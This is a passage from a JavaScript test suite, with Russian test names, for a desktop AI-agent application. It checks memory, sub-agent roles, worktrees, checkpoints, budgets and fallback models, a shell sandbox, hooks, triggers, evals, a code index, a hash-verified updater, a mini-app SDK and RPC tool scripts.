  fs.writeFileSync(path.join(dir, 'models-legacy.json'), JSON.stringify({ models: [{ id: 'm-legacy', type: 'cloud', name: 'L', baseUrl: 'https://api.example.com', apiKey: 'legacy-key-123' }] }));
  await legacy.init();
  const legacyRaw = fs.readFileSync(path.join(dir, 'models-legacy.json'), 'utf8');
  assert.ok(!legacyRaw.includes('legacy-key-123'));
  assert.equal(legacy.get('m-legacy').apiKey, 'legacy-key-123');
});

test('улучшенная память: выключатель, ранжирование/контекст, консолидация, конфликты, обратная связь и as_of', async () => {
  const dir = tmp('mem-enh');
  const memory = new Memory(dir);
  await memory.init();
  const settings = { memoryExperimental: false };
  const enh = new MemoryEnhancer({ memory, getSettings: () => settings });
  const off = await enh.buildContext('кот');
  assert.equal(off.enabled, false);
  assert.equal(enh.status().enabled, false);
  settings.memoryExperimental = true;
  memory.upsertFact({ subject: 'Кот', attribute: 'цвет', value: 'рыжий', source: 'user' });
  memory.upsertFact({ subject: 'Кот', attribute: 'возраст', value: 'три года', source: 'user' });
  const ctx = await enh.buildContext('какого цвета кот', { k: 5, budgetChars: 1200 });
  assert.equal(ctx.enabled, true);
  assert.ok(ctx.text.includes('улучшенная память'));
  assert.ok(ctx.items.length >= 1);
  assert.ok(ctx.text.length <= 1500);
  const cons = await enh.consolidate();
  assert.equal(cons.ok, true);
  assert.ok(cons.topics.length >= 1, 'должна появиться авто-тема по субъекту Кот');
  const conflicts = enh.detectConflicts([
    { id: 1, subject: 'Кот', attribute: 'цвет', value: 'рыжий', status: 'active' },
    { id: 2, subject: 'Кот', attribute: 'цвет', value: 'не рыжий', status: 'active' },
  ]);
  assert.equal(conflicts.length, 1);
  const facts = memory.listFacts({ subject: 'Кот', status: 'active' });
  const f = facts[0];
  enh.setImportanceForFact(f.id, 0.95, { scope: 'global' });
  const fb = enh.recordFeedback({ entity: 'fact', ref: String(f.id), helpful: true, note: 'полезно' });
  assert.equal(fb.ok, true);
  assert.ok(enh.status().feedback >= 1);
  const hist = memory.factHistory('Кот', 'цвет');
  assert.ok(hist.length >= 1);
  const asof = enh.history({ subject: 'Кот', attribute: 'цвет', asOf: Date.now() });
  assert.ok(asof.length >= 1);
  const handoff = await enh.buildHandoff({});
  assert.equal(handoff.enabled, true);
  memory.close();
});

test('роли суб-агентов: встроенные, файл .ferst/agents, парсинг frontmatter, удаление', async () => {
  const dir = tmp('roles');
  const builtin = rolesLib.listSubagentRoles({ appRoot: ROOT, dataDir: path.join(dir, 'data'), workspace: dir });
  for (const name of ['reviewer', 'researcher', 'tester', 'coder']) assert.ok(builtin.some((r) => r.name === name), 'нет встроенной роли ' + name);
  const saved = await rolesLib.saveSubagentRole({
    name: 'BugHunter', description: 'Ищет баги', model: 'm1', tools: ['read_file', 'search_files'],
    maxSteps: 12, isolation: 'worktree', prompt: 'Ты ищешь баги.',
  }, { workspace: dir, dataDir: path.join(dir, 'data'), appRoot: ROOT });
  assert.equal(saved.name, 'bughunter');
  assert.ok(fs.existsSync(path.join(dir, '.ferst', 'agents', 'bughunter.md')));
  const got = rolesLib.getSubagentRole('bughunter', { workspace: dir, dataDir: path.join(dir, 'data'), appRoot: ROOT });
  assert.equal(got.model, 'm1');
  assert.deepEqual(got.tools, ['read_file', 'search_files']);
  assert.equal(got.maxSteps, 12);
  assert.equal(got.isolation, 'worktree');
  assert.ok(got.prompt.includes('баги'));
  assert.equal(await rolesLib.removeSubagentRole('bughunter', { workspace: dir, dataDir: path.join(dir, 'data'), appRoot: ROOT }), true);
  assert.equal(rolesLib.getSubagentRole('bughunter', { workspace: dir, dataDir: path.join(dir, 'data'), appRoot: ROOT }), null);
});

test('worktrees: создание, коммит изменений, бесконфликтный merge и удаление worktree', async (t) => {
  const dir = tmp('worktree');
  const git = (args, cwd = dir) => spawnSyncNewFeat('git', args, { cwd, encoding: 'utf8', windowsHide: true });
  const init = git(['init']);
  if (init.status !== 0) { t.skip('git недоступен'); return; }
  git(['config', 'user.email', 'unit@ferst.local']);
  git(['config', 'user.name', 'Unit']);
  fs.writeFileSync(path.join(dir, 'a.txt'), 'base\n');
  git(['add', '-A']);
  const c0 = git(['commit', '-m', 'init']);
  if (c0.status !== 0) { t.skip('git commit недоступен'); return; }
  assert.equal(worktreesLib.isGitRepo(dir), true);
  const root = worktreesLib.repoRootOf(dir);
  const oldEnv = process.env.FERST_WORKTREE_ROOT;
  process.env.FERST_WORKTREE_ROOT = path.join(dir, '..', path.basename(dir) + '-worktrees');
  try {
    const wt = worktreesLib.createWorktree({ repoRoot: dir, id: 'unit-1' });
    assert.equal(wt.ok, true, wt.error || '');
    assert.ok(wt.path && fs.existsSync(wt.path));
    fs.writeFileSync(path.join(wt.path, 'a.txt'), 'base\nfrom wt\n');
    const commit = worktreesLib.commitWorktree({ worktree: wt, message: 'wt change' });
    assert.equal(commit.ok, true, commit.error || '');
    assert.equal(commit.committed, true);
    assert.ok(commit.commits >= 1);
    const merged = worktreesLib.mergeWorktree({ repoRoot: root, worktree: wt, message: 'merge wt' });
    assert.equal(merged.ok, true, merged.error || '');
    assert.equal(merged.merged, true);
    assert.ok(fs.readFileSync(path.join(dir, 'a.txt'), 'utf8').includes('from wt'));
  } finally {
    if (oldEnv === undefined) delete process.env.FERST_WORKTREE_ROOT; else process.env.FERST_WORKTREE_ROOT = oldEnv;
  }
});

test('контрольные точки: снимок сессии + откат файловых снапшотов после точки', async () => {
  const dir = tmp('checkpoint');
  const sessionId = 's-cp-1';
  const file = path.join(dir, 'doc.txt');
  fs.writeFileSync(file, 'before\n');
  const snapshots = new SnapshotStore(dir);
  const checkpoints = new CheckpointStore({ root: dir, dataDir: path.join(dir, 'data') });
  const session = { id: sessionId, title: 'Test', messages: [{ role: 'user', content: 'первое' }] };
  const cp = await checkpoints.create({ sessionId, session, label: 'до правки' });
  assert.ok(cp.id.startsWith('cp-'));
  const snap = await snapshots.record({ sessionId, absPath: file, rootDir: dir, tool: 'write_file' });
  assert.ok(snap && snap.batchId);
  fs.writeFileSync(file, 'after\n');
  session.messages.push({ role: 'assistant', content: 'изменил', toolCalls: [{ snapshot: snap.batchId }] });
  const list = await checkpoints.list(sessionId);
  assert.equal(list.length, 1);
  const restored = await checkpoints.restore({ sessionId, id: cp.id, currentSession: session, snapshotStore: snapshots });
  assert.equal(restored.ok, true);
  assert.equal(restored.restoredSnapshots, 1);
  assert.equal(fs.readFileSync(file, 'utf8'), 'before\n');
  assert.equal(session.messages.length, 1);
  assert.equal(session.messages[0].content, 'первое');
  const savedCp = await checkpoints.create({ sessionId, session, label: 'вторая' });
  assert.equal(await checkpoints.remove(sessionId, savedCp.id), true);
});

test('fallback и бюджет: RoutedEngine переключается до первых токенов, бюджет блокирует расход', async () => {
  const cfg = normalizeBudgetConfig({ dailyUsd: 5, sessionUsd: 1, warnPercent: 50, cheapModelId: 'm-cheap' });
  assert.equal(cfg.dailyUsd, 5);
  assert.equal(cfg.warnPercent, 50);
  const fakeStats = {
    data: { byDay: { [new Date().toISOString().slice(0, 10)]: { prompt: 100000, completion: 50000, cachedPrompt: 0 } } },
    costOf: () => 2,
    session: () => ({ costUsd: 0.6 }),
  };
  const settings = { budget: cfg };
  const bm = new BudgetManager({ getTokenStats: () => fakeStats, getSettings: () => settings });
  const st = bm.status('s1');
  assert.equal(st.configured, true);
  assert.equal(st.warning, true);
  assert.equal(st.exceeded, false);
  const s2 = bm.check('s1');
  assert.equal(s2.warning, true);
  assert.ok(s2.scopes.some((x) => x.scope === 'daily'));
  // превышение дневного лимита
  fakeStats.data.byDay[new Date().toISOString().slice(0, 10)].prompt = 1000000;
  fakeStats.costOf = () => 10;
  assert.throws(() => bm.check('s1'), /Лимит бюджета исчерпан/);
  settings.budget = normalizeBudgetConfig({});
  // fallback: первый движок падает до дельт — второй отвечает
  const primary = { model: 'p', contextLength: 1000, async chat() { const e = new Error('boom'); e.status = 503; throw e; } };
  const fallback = { model: 'f', contextLength: 2000, async chat(opts) { if (opts.onDelta) opts.onDelta({ type: 'content', text: 'ok' }); return { content: 'ok', usage: { prompt_tokens: 1, completion_tokens: 1 } }; } };
  const routed = new RoutedEngine({ primary, fallbacks: [fallback] });
  const res = await routed.chat({ messages: [], onDelta: () => {} });
  assert.equal(res.content, 'ok');
  assert.equal(res._fallbackIndex, 1);
  assert.equal(res._modelUsed, 'f');
  assert.equal(routed.model, 'f');
  // если уже начали получать токены — не дублируем ответ через резервную модель
  const p2 = { model: 'p2', async chat(opts) { if (opts.onDelta) opts.onDelta({ type: 'content', text: 'partial' }); throw new Error('mid'); } };
  let called = false;
  const f2 = { model: 'f2', async chat() { called = true; return { content: 'bad' }; } };
  const routed2 = new RoutedEngine({ primary: p2, fallbacks: [f2] });
  await assert.rejects(() => routed2.chat({ messages: [], onDelta: () => {} }));
  assert.equal(called, false);
});

test('песочница shell: аргументы bwrap/sandbox-exec/docker и статус', () => {
  const dir = tmp('sandbox');
  const b = sandboxLib.buildBwrapArgs('echo hi', { cwd: dir });
  assert.ok(b.includes('--unshare-all'));
  assert.ok(b.includes('--ro-bind'));
  assert.ok(b.includes('--chdir'));
  const s = sandboxLib.buildSandboxExecArgs('echo hi', { cwd: dir });
  assert.equal(s[0], '-p');
  assert.ok(s[1].includes('deny network*'));
  const d = sandboxLib.buildDockerArgs('echo hi', { cwd: dir });
  assert.ok(d.includes('--network'));
  assert.ok(d.includes('none'));
  assert.ok(d.includes('--cap-drop'));
  const prep = sandboxLib.prepareSandboxedCommand('echo hi', { cwd: dir, backend: 'unknown' });
  assert.equal(prep.supported, false);
  const det = sandboxLib.detectSandbox({ force: true });
  assert.equal(typeof det.supported, 'boolean');
  assert.equal(typeof det.backend, 'string');
});

test('хуки: добавление, запуск команды с событием и блокировка pre_tool при ошибке', async () => {
  const dir = tmp('hooks');
  const hm = new HookManager({ root: dir, dataDir: path.join(dir, 'data') });
  await hm.init();
  const h = await hm.add({ name: 'echo', event: 'pre_tool', command: 'node -e "process.stdout.write(process.env.FERST_HOOK_EVENT||\'\')"', timeoutMs: 8000 });
  assert.ok(h.id.startsWith('hook-'));
  const res = await hm.run('pre_tool', { tool: 'read_file', path: 'a.txt' });
  assert.equal(res.length, 1);
  assert.equal(res[0].ok, true);
  assert.ok(String(res[0].stdout || '').includes('pre_tool'));
  const bad = await hm.add({ name: 'bad', event: 'pre_tool', command: 'node -e "process.exit(3)"', blockOnError: true, timeoutMs: 8000 });
  const res2 = await hm.run('pre_tool', { tool: 'write_file' });
  assert.ok(res2.some((r) => r.hookId === bad.id && r.blocked === true));
  await hm.update(h.id, { enabled: false });
  assert.equal(hm.get(h.id).enabled, false);
  assert.equal(hm.list().length, 2);
  await hm.remove(bad.id);
  assert.equal(hm.list().length, 1);
  assert.equal((await hm.update(h.id, { event: 'command_result' })).event, 'command_result');
  await assert.rejects(() => hm.add({ event: 'nope', command: 'echo x' }));
});

test('триггеры: webhook с токеном, test_result по команде и действия onFire', async () => {
  const dir = tmp('triggers');
  const fired = [];
  const tm = new TriggerManager({ root: dir, dataDir: path.join(dir, 'data'), onFire: async (trigger, event) => { fired.push({ id: trigger.id, type: trigger.type, event }); }, logger: { debug() {}, info() {}, warn() {}, error() {} } });
  await tm.init();
  const wh = await tm.add({ name: 'hook', type: 'webhook' });
  assert.ok(wh.token && wh.token.length >= 16);
  assert.equal(await tm.fireWebhook(wh.id, 'wrong-token', {}), null);
  const r1 = await tm.fireWebhook(wh.id, wh.token, { hello: 1 });
  assert.equal(r1.ok, true);
  assert.equal(fired.length, 1);
  const wh2 = await tm.add({ name: 'with-action', type: 'webhook', action: { type: 'prompt', prompt: 'Привет' } });
  assert.equal(wh2.action.type, 'prompt');
  await tm.add({ name: 'after-tests', type: 'test_result', successOnly: true });
  const r2 = await tm.emit('command_result', { command: 'npm test', exit_code: 0, stdout: 'ok' });
  assert.ok(Array.isArray(r2) && r2.length >= 1);
  assert.ok(fired.some((f) => f.type === 'test_result'));
  const r3 = await tm.emit('command_result', { command: 'npm test', exit_code: 1 });
  assert.equal(r3.length, 0);
  const tst = await tm.test(wh.id);
  assert.equal(tst.ok, true);
  await tm.update(wh.id, { enabled: false });
  assert.equal(await tm.fireWebhook(wh.id, wh.token, {}), null);
  tm.stop();
});

test('трассы и eval: запись/чтение/удаление трассы, задачи, прогон и оценка', async () => {
  const dir = tmp('traces');
  const ts = new TraceStore({ root: dir, dir: path.join(dir, 'data', 'traces') });
  await ts.init();
  const tr = await ts.start({ sessionId: 's1', profileId: 'default', model: 'mock', userMessage: 'привет', title: 'Тест' });
  assert.ok(tr.id);
  await ts.append(tr.id, { type: 'content', text: 'ответ' });
  await ts.append(tr.id, { type: 'tool_call', tool: 'read_file', ok: true });
  const sum = await ts.finish(tr.id, { ok: true });
  assert.equal(sum.toolCalls, 1);
  const full = await ts.get(tr.id);
  assert.equal(full.events.length, 2);
  const list = await ts.list({ limit: 10 });
  assert.ok(list.some((x) => x.id === tr.id));
  assert.equal(await ts.remove(tr.id), true);
  assert.equal(await ts.get(tr.id), null);

  assert.equal(scoreTask({ expect_contains: ['привет'], forbid_contains: ['секрет'], expect_regex: ['\\d+'] }, 'Привет 42').ok, true);
  assert.equal(scoreTask({ expect_contains: ['нет'] }, 'привет').ok, false);
  const er = new EvalRunner({ root: dir, dataDir: path.join(dir, 'data') });
  await er.init();
  const saved = await er.saveTasks([
    { id: 't1', prompt: 'скажи привет', expect_contains: ['привет'] },
    { id: 't2', prompt: 'дважды два', expect_regex: ['4'] },
  ]);
  assert.equal(saved.length, 2);
  assert.equal((await er.listTasks()).length, 2);
  const run = await er.run({ runPrompt: async (task) => (task.id === 't1' ? 'Привет!' : 'ответ 4') });
  assert.equal(run.total, 2);
  assert.equal(run.passed, 2);
  assert.equal(run.failed, 0);
  const rawResults = JSON.parse(fs.readFileSync(er.resultsFile, 'utf8'));
  assert.equal(rawResults.runs[0].id, run.id);
});

test('индекс кодовой базы: сборка, поиск символов/файлов и repo-map', async (t) => {
  const dir = tmp('codeindex');
  fs.mkdirSync(path.join(dir, 'src'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'src', 'math.js'), 'export function calculateSum(a, b) {\n  return a + b;\n}\nexport class CalculatorWidget {}\n');
  fs.writeFileSync(path.join(dir, 'src', 'use.js'), 'import { calculateSum } from "./math.js";\nexport const total = calculateSum(1, 2) + calculateSum(3, 4);\n');
  fs.writeFileSync(path.join(dir, 'aaa_isolated.js'), 'export function lonelyHelper() {\n  return 1;\n}\n');
  fs.writeFileSync(path.join(dir, 'README.md'), '# Demo\ncalculateSum documentation\n');
  const git = (args) => spawnSyncNewFeat('git', args, { cwd: dir, encoding: 'utf8', windowsHide: true });
  if (git(['init']).status === 0) {
    git(['config', 'user.email', 'unit@ferst.local']);
    git(['config', 'user.name', 'Unit']);
    git(['add', '-A']);
    git(['commit', '-m', 'initial add calculateSum feature']);
  }
  const ci = new CodeIndex({ root: dir, dataDir: path.join(dir, 'data') });
  const index = await ci.build({ force: true });
  assert.ok(index.files >= 2);
  const st = await ci.status();
  assert.ok(st.files >= 2);
  const found = await ci.search('calculateSum', { limit: 10 });
  assert.ok(Array.isArray(found.results) && found.results.length >= 1);
  assert.ok(found.results.some((r) => r.path === 'src/math.js'));
  const cls = await ci.search('CalculatorWidget', { limit: 10, includeGit: false });
  assert.ok(cls.results.some((r) => r.type === 'symbol' || r.path === 'src/math.js'));
  const map = await ci.repoMap({ maxChars: 4000 });
  assert.ok(map.includes('math.js'));
  assert.match(map, /Ключевые символы \(по связности\)/, 'repo-map содержит секцию ключевых символов');
  assert.match(map, /calculateSum — src\/math\.js:1 \(ссылок: \d+\)/, 'calculateSum отранжирован по внешним ссылкам');
  assert.ok(map.indexOf('src/math.js') < map.indexOf('aaa_isolated.js'), 'связный файл должен идти выше изолированного');
  const ranked = require('../src/code-index').rankRepoMap;
  assert.equal(typeof ranked, 'function');
  // Структурированный граф для визуализации «Карта кода»
  const graph = await ci.repoGraph({ maxNodes: 50, maxLinks: 100 });
  assert.equal(graph.ok, undefined);
  assert.ok(Array.isArray(graph.nodes) && graph.nodes.length >= 2);
  assert.ok(graph.nodes.some((n) => n.path === 'src/math.js' && n.symbols.some((s) => s.name === 'calculateSum')));
  const edge = graph.links.find((l) => l.source === 'src/use.js' && l.target === 'src/math.js');
  assert.ok(edge && edge.weight >= 1, 'ребро use.js → math.js по ссылкам на calculateSum');
  assert.ok(edge.symbols.some((s) => s.name === 'calculateSum'));
  const mathNode = graph.nodes.find((n) => n.path === 'src/math.js');
  assert.ok(mathNode.incoming >= 1, 'у math.js есть входящая связь');
  assert.ok(graph.keySymbols.some((k) => k.name === 'calculateSum'));
  assert.ok(graph.stats.files >= 2 && graph.stats.symbols >= 2);
  // Фильтрация по лимиту узлов/рёбер
  const smallGraph = await ci.repoGraph({ maxNodes: 5, maxLinks: 10 });
  assert.ok(smallGraph.nodes.length <= 5);
  assert.ok(smallGraph.links.length <= 10);
});

test('автообновление: проверка манифеста, загрузка с SHA-256 и отклонение подмены', async (t) => {
  assert.equal(compareVersions('1.10.0', '1.9.0'), 1);
  assert.equal(compareVersions('1.9.0', '1.9.0'), 0);
  const payload = Buffer.from('fake installer bytes '.repeat(100));
  const sha = cryptoNewFeat.createHash('sha256').update(payload).digest('hex');
  const dir = tmp('updater');
  let baseUrl = '';
  const srv = httpNewFeat.createServer((req, res) => {
    if (req.url === '/manifest.json') {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ version: '1.10.0', url: baseUrl + '/INFINITY-AGENT-1.10.0-setup.exe', sha256: sha, notes: 'Новая версия' }));
    } else if (req.url === '/INFINITY-AGENT-1.10.0-setup.exe') {
      res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Length': payload.length });
      res.end(payload);
    } else { res.writeHead(404); res.end('no'); }
  });
  await new Promise((resolve) => srv.listen(0, '127.0.0.1', resolve));
  baseUrl = `http://127.0.0.1:${srv.address().port}`;
  try {
    const up = new Updater({ app: { getVersion: () => '1.9.0', getPath: () => dir }, downloadDir: path.join(dir, 'updates'), configFile: path.join(dir, 'update-config.json'), manifestUrl: baseUrl + '/manifest.json' });
    const chk = await up.check();
    assert.equal(chk.ok, true);
    assert.equal(chk.available, true);
    assert.equal(chk.latestVersion, '1.10.0');
    const dl = await up.download(chk.manifest);
    assert.equal(dl.ok, true);
    assert.ok(fs.existsSync(dl.file));
    assert.equal(fs.readFileSync(dl.file).length, payload.length);
    assert.equal((await verifySha256(dl.file, sha)).ok, true);
    await assert.rejects(() => up.download({ ...chk.manifest, sha256: '0'.repeat(64) }), /SHA-256/);
    assert.throws(() => normalizeManifest({ version: '1.0.0', url: 'ftp://x/y' }), /http/);
  } finally {
    await new Promise((resolve) => srv.close(resolve));
  }
});

test('UI и API новых возможностей: настройки, панели и маршруты присутствуют', () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  for (const id of ['setMemoryExperimental', 'setShellSandbox', 'setBudgetDaily', 'fallbackModelsList', 'setPaneAdvanced', 'advRolesList', 'advHooksList', 'advTriggersList', 'advCpList', 'advTracesList', 'advEvalsTasks', 'advCodeQuery', 'btnAdvUpdateCheck']) {
    assert.ok(html.includes(`id="${id}"`), 'нет элемента #' + id);
  }
  assert.ok(app.includes('function renderFallbackModelsUi'));
  assert.ok(app.includes('function loadAdvancedPanel'));
  assert.ok(app.includes('btnMemoryConsolidate'));
  for (const route of ['/api/security/status', '/api/budget', '/api/memory/enhanced', '/api/memory/consolidate', '/api/roles', '/api/checkpoints', '/api/hooks', '/api/triggers', '/api/traces', '/api/evals', '/api/code-index/search', '/api/code-index/graph']) {
    assert.ok(srv.includes(route), 'нет API-маршрута ' + route);
  }
  assert.ok(srv.includes('memoryExperimental: s.memoryExperimental === true'));
  assert.ok(srv.includes('shellSandbox: s.shellSandbox === true'));
  assert.ok(srv.includes('fallbackModels: Array.isArray(s.fallbackModels)'));
  const builderCfgPath = [path.join(ROOT, 'electron-builder.config.js'), path.join(ROOT, '..', 'electron-builder.config.js')].find((p) => fs.existsSync(p)) || '';
  assert.ok(builderCfgPath && fs.readFileSync(builderCfgPath, 'utf8').includes('FERST_WIN_CERT_FILE'));
  assert.ok(fs.readFileSync(path.join(ROOT, 'electron', 'main.js'), 'utf8').includes('ferst:updaterCheck'));
  // Визуализация «Карта кода»: кнопка в браузере, модалка, скрипт и API
  assert.ok(html.includes('id="btnBrowserCodeMap"') && html.includes('id="codeMapModal"') && html.includes('code-map-graph.js'), 'HTML карты кода');
  assert.ok(app.includes('function openCodeMapModal(') && app.includes("$('#btnBrowserCodeMap')?.addEventListener('click', openCodeMapModal)"), 'кнопка карты кода в браузере');
  const cmJs = fs.readFileSync(path.join(ROOT, 'public', 'code-map-graph.js'), 'utf8');
  assert.ok(cmJs.includes('class CodeMapGraphView') && cmJs.includes('_renderTreemap') && cmJs.includes('exportSvgFile'), 'модуль визуализации карты кода');
  assert.ok(html.includes('data-cm-mode="orbit"') && html.includes('data-cm-mode="prism"') && html.includes('id="cmPrism"') && html.includes('id="cmPrismRibbons"'), 'HTML режимов Орбита/Призма');
  assert.ok(cmJs.includes('_renderOrbit') && cmJs.includes('_renderPrism') && cmJs.includes('_drawPrismRibbons') && cmJs.includes('cm-orbit-node') && cmJs.includes('cm-prism-card') && cmJs.includes('_exportPrismSvgMarkup'), 'режимы Орбита и Призма в модуле карты кода');
  const cmCss = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  assert.ok(cmCss.includes('.cm-orbit-node') && cmCss.includes('.cm-prism-card') && cmCss.includes('.cm-prism-ribbon'), 'стили режимов Орбита и Призма');
  assert.ok(srv.includes('/api/code-index/graph') && fs.readFileSync(path.join(ROOT, 'src', 'code-index.js'), 'utf8').includes('async repoGraph('), 'API графа кода');
});

test('miniapps SDK: инъекция токена/SDK в HTML, HMAC-привязка к slug и профилю, window.ferst.ask/agent API', async () => {
  const { miniappToken, injectMiniappSdk } = require('../src/miniapps');
  const { MINIAPP_SDK } = require('../src/miniapp-sdk');
  const tDefault = miniappToken('secret-api-token', 'demo-app', 'default');
  const tOther = miniappToken('secret-api-token', 'demo-app', 'other-profile');
  const tOtherSlug = miniappToken('secret-api-token', 'other-app', 'default');
  assert.equal(tDefault.length, 64);
  assert.notEqual(tDefault, tOther);
  assert.notEqual(tDefault, tOtherSlug);
  const html = '<!doctype html><html><head><title>Demo</title></head><body><h1>Hi</h1></body></html>';
  const injected = injectMiniappSdk(html, { slug: 'demo-app', profileId: 'default', token: tDefault });
  assert.ok(injected.includes('window.FERST_MINIAPP='));
  assert.ok(injected.includes('/miniapp-api/sdk.js'));
  assert.ok(injected.includes('name="ferst-miniapp-token"'));
  assert.ok(injected.indexOf('FERST_MINIAPP') < injected.indexOf('<title>'), 'SDK должен подключаться до скриптов страницы');
  assert.equal((injected.match(/FERST_MINIAPP=/g) || []).length, 1);
  assert.equal(injectMiniappSdk(injected, { slug: 'demo-app', profileId: 'default', token: tDefault }), injected, 'повторная инъекция идемпотентна');
  const noHead = injectMiniappSdk('<html><body>x</body></html>', { slug: 'demo-app', profileId: 'default', token: tDefault });
  assert.ok(noHead.includes('<head>') && noHead.includes('FERST_MINIAPP='));
  // SDK исполняется как браузерный скрипт и общается с /miniapp-api
  new Function('window', 'fetch', MINIAPP_SDK);
  const calls = [];
  const jsonResponse = (obj) => new Response(JSON.stringify(obj), { status: 200, headers: { 'Content-Type': 'application/json' } });
  const sseChunks = [
    'data: {"type":"start","slug":"demo-app"}\n\n',
    'data: {"type":"delta","text":"При"}\n\n',
    'data: {"type":"delta","text":"вет"}\n\n',
    'data: {"type":"done","text":"Привет","model":"mock-model","ms":12}\n\n',
  ];
  const sseResponse = () => new Response(new ReadableStream({
    start(c) { for (const ch of sseChunks) c.enqueue(new TextEncoder().encode(ch)); c.close(); },
  }), { status: 200, headers: { 'Content-Type': 'text/event-stream' } });
  const fakeFetch = async (url, init) => {
    calls.push({ url, init });
    if (url === '/miniapp-api/ask') {
      const body = JSON.parse(init.body || '{}');
      if (body.stream) return sseResponse();
      return jsonResponse({ ok: true, text: 'Ответ агента', model: 'mock-model', usage: { promptTokens: 3, completionTokens: 2, costUsd: 0 }, ms: 5, sessionId: 'miniapp-demo-app' });
    }
    if (url === '/miniapp-api/chat/send') return jsonResponse({ ok: true, sessionId: 'sess-1', started: true });
    if (url === '/miniapp-api/info') return jsonResponse({ ok: true, slug: 'demo-app', agent: { model: 'mock-model' }, capabilities: ['ask'] });
    return new Response('not found', { status: 404 });
  };
  const windowObj = { FERST_MINIAPP: { slug: 'demo-app', profileId: 'default', token: tDefault, apiBase: '/miniapp-api' } };
  new Function('window', 'fetch', MINIAPP_SDK)(windowObj, fakeFetch);
  assert.ok(windowObj.ferst && windowObj.FerstMiniApp === windowObj.ferst);
  const answer = await windowObj.ferst.ask('Привет, агент', { system: 'Кратко', history: [{ role: 'user', content: 'раньше' }] });
  assert.equal(answer, 'Ответ агента');
  assert.equal(calls[0].url, '/miniapp-api/ask');
  assert.equal(calls[0].init.headers['X-Ferst-Miniapp-Token'], tDefault);
  assert.equal(calls[0].init.headers['X-Ferst-Miniapp-Slug'], 'demo-app');
  assert.equal(calls[0].init.headers['X-Ferst-Profile'], 'default');
  const sentBody = JSON.parse(calls[0].init.body);
  assert.equal(sentBody.prompt, 'Привет, агент');
  assert.equal(sentBody.system, 'Кратко');
  assert.equal(sentBody.history[0].content, 'раньше');
  const detailed = await windowObj.ferst.agent.ask('Ещё вопрос', { tools: true });
  assert.equal(detailed.model, 'mock-model');
  assert.equal(JSON.parse(calls[1].init.body).tools, true);
  const streamRes = await windowObj.ferst.agent.askStream('Поток', { onDelta: (t) => { (windowObj._deltas || (windowObj._deltas = [])).push(t); } });
  assert.equal(streamRes.text, 'Привет');
  assert.equal(streamRes.model, 'mock-model');
  assert.equal(streamRes.ms, 12);
  assert.equal(windowObj._deltas.join(''), 'Привет');
  const chatRes = await windowObj.ferst.agent.sendToChat({ message: 'Сделай в основном чате' });
  assert.equal(chatRes.sessionId, 'sess-1');
  const chatCall = calls[calls.length - 1];
  assert.equal(chatCall.url, '/miniapp-api/chat/send');
  assert.equal(JSON.parse(chatCall.init.body).message, 'Сделай в основном чате');
  const infoRes = await windowObj.ferst.agent.info();
  assert.equal(infoRes.slug, 'demo-app');

  const srv = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  const appJs = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const indexHtml = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  for (const needle of ['/miniapp-api/sdk.js', '/miniapp-api/info', '/miniapp-api/ask', '/miniapp-api/chat/send', 'handleMiniappApi', 'authenticateMiniappRequest', 'injectMiniappSdk', 'Access-Control-Allow-Headers', 'X-Ferst-Miniapp-Token']) {
    assert.ok(srv.includes(needle), 'server.js должен содержать ' + needle);
  }
  assert.ok(appJs.includes('function miniappUrlWithProfile(') && appJs.includes('openMiniApp(m.slug, m.title || m.slug, state.profileId || FERST_PROFILE || \'\')'));
  assert.ok(indexHtml.includes('ferst.ask(') && indexHtml.includes('Мини-приложения могут вызывать агента'));
});

test('rpc-скрипты: Python вызывает инструменты через RPC (zero-context-cost), права, аудит и лимиты', async () => {
  const dir = tmp('rpc');
  const ws = path.join(dir, 'ws');
  fs.mkdirSync(ws, { recursive: true });
  const settings = { permissions: { mode: 'auto', rules: [] }, workspace: ws };
  const permissions = new PermissionManager({ getSettings: () => settings });
  const audit = new AuditLog(dir);
  const registry = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions, audit });
  await registry.init();
  assert.ok(registry.tools.has('run_rpc_script'), 'инструмент run_rpc_script зарегистрирован');
  assert.ok(Object.keys(RISKY_TOOLS).includes('run_rpc_script'), 'run_rpc_script должен быть в списке рискованных');
  if (!registry.pythonInfo) return; // без Python проверяем только регистрацию
  const session = { id: 'sess-rpc', workspace: ws };
  fs.writeFileSync(path.join(ws, 'secret.txt'), 'UNIQUE_INNER_CONTENT_ABC123', 'utf8');

  const code = [
    'import json',
    'from ferst_rpc import call, call_tool, try_call, list_tools, ToolError',
    'secret = call("read_file", {"path": "secret.txt"})',
    'calc = call_tool("calc", {"expression": "6*7"})',
    'call("write_file", {"path": "out/rpc.txt", "content": "from rpc: " + calc})',
    'bad = try_call("calc", {"expression": "1/0"})',
    'try:',
    '    call("no_such_tool_xyz", {})',
    'except ToolError as e:',
    '    err = str(e)',
    'names = [x["name"] for x in list_tools()]',
    'print(json.dumps({"secret_len": len(secret), "calc": calc, "bad_ok": bad.get("ok"), "err_has_name": "no_such_tool_xyz" in err, "has_read": "read_file" in names, "has_self": "run_rpc_script" in names}, ensure_ascii=False))',
  ].join('\n');
  const out = await registry.execute('run_rpc_script', JSON.stringify({ code }), { session, toolCallId: 'rpc-1' });
  assert.equal(out.ok, true, out.error || out.result);
  assert.match(out.result, /exit_code: 0/);
  assert.match(out.result, /6\*7 = 42/);
  assert.match(out.result, /"bad_ok": false/);
  assert.match(out.result, /"err_has_name": true/);
  assert.match(out.result, /"has_read": true/);
  assert.match(out.result, /"has_self": false/, 'list_tools не показывает сам run_rpc_script');
  assert.match(out.result, /RPC: 5 вызовов/);
  assert.ok(!out.result.includes('UNIQUE_INNER_CONTENT_ABC123'), 'промежуточный результат read_file не попадает в контекст модели');
  assert.equal(fs.readFileSync(path.join(ws, 'out', 'rpc.txt'), 'utf8'), 'from rpc: 6*7 = 42');

  // script-файл + args + cwd
  fs.mkdirSync(path.join(ws, 'sub'), { recursive: true });
